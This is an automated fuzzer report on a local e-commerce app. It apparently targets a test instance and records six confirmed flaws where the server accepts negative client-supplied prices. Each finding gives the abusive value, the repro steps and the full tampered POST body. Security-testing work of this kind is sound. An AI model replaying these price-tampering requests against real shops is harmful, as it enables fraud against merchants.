# Fuzzer report — tomiwa-ecommerce

- Run id: `20261202-223956`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| flow_logic | 1 |
| logic_param | 5 |
| **total** | 6 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-0.01` | invariant |
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-1` | invariant |
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-999999.99` | invariant |
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-2147483648` | invariant |
| logic_param | `POST http://localhost:9097/item?id=19` | `price` | `-1e-07` | invariant |
| flow_logic | `POST http://localhost:9097/item?id=19` | `price` | `-1` | logic |

## Confirmed findings (with evidence)

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-0.01`
- detail: invariant 'price >= 1' broken: server accepted price=-0.01 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -0.01, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': '2cba955a3baecf3032580dc0463709dc'}}
  mutating_response: {'status': 200, 'size': 16511, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13537, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-1`
- detail: invariant 'price >= 1' broken: server accepted price=-1 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -1, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': '3f2c64b4a3ee49fcb09302efee6a0fb5'}}
  mutating_response: {'status': 200, 'size': 16511, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13537, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-999999.99`
- detail: invariant 'price >= 1' broken: server accepted price=-999999.99 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -999999.99, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': 'f4ffc72abfb587a6722a7cfe127ac01d'}}
  mutating_response: {'status': 200, 'size': 16529, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13573, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### logic_param — logic-4
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-2147483648`
- detail: invariant 'price >= 1' broken: server accepted price=-2147483648 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -2147483648, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': 'acd08db398c35e1d5f28ed60beeeea40'}}
  mutating_response: {'status': 200, 'size': 16547, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13609, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### logic_param — logic-5
- oracle: `invariant`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-1e-07`
- detail: invariant 'price >= 1' broken: server accepted price=-1e-07 and completed the flow
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'identity': 'attacker', 'body': {'cart': 'Add to Cart', 'id': 19, 'title': 'Fresh Produce, Baby Peeled Carrots, 1lb Bag', 'price': -1e-07, 'description': 'Baby peeled carrots, 1lb bag', 'category': 'Fresh Produce', 'quantity': 1, 'image': 'views/images/product.jpg', 'token': '68b59fe239bc06277f9a7ccf7437d81d'}}
  mutating_response: {'status': 200, 'size': 16508, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  final_response: {'status': 200, 'size': 13531, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compatible" content="IE=edge">\n  <meta name="descrip…
  ```

### flow_logic — flow-2
- oracle: `logic`
- endpoint: `POST http://localhost:9097/item?id=19`
- candidate parameter/field: `price` = `-1`
- detail: total integrity broken: server accepted price=-1; baseline {'subtotal': 1.17, 'total': 1.17} is consistent but tampered {'subtotal': -1.0, 'total': -1.0} is not (total != subtotal + tax)
- repro:
  1. GET /cart-remove-item?id=19
  2. GET /item?id=19
  3. POST /item?id=19
  4. GET /cart
- evidence:

  ```json
  baseline_totals: {'subtotal': 1.17, 'total': 1.17}
  tampered_totals: {'subtotal': -1.0, 'total': -1.0}
  mutated: {'method': 'POST', 'url': 'http://localhost:9097/item?id=19', 'status': 200, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n  <!-- Basic Page Needs\n  ================================================== -->\n  <meta charset="utf-8">\n  <title>Yem Yem Supermarket</title>\n\n  <!-- Mobile Specific Metas\n  ================================================== -->\n  <meta http-equiv="X-UA-Compati…
  field: price
  value: -1
  ```
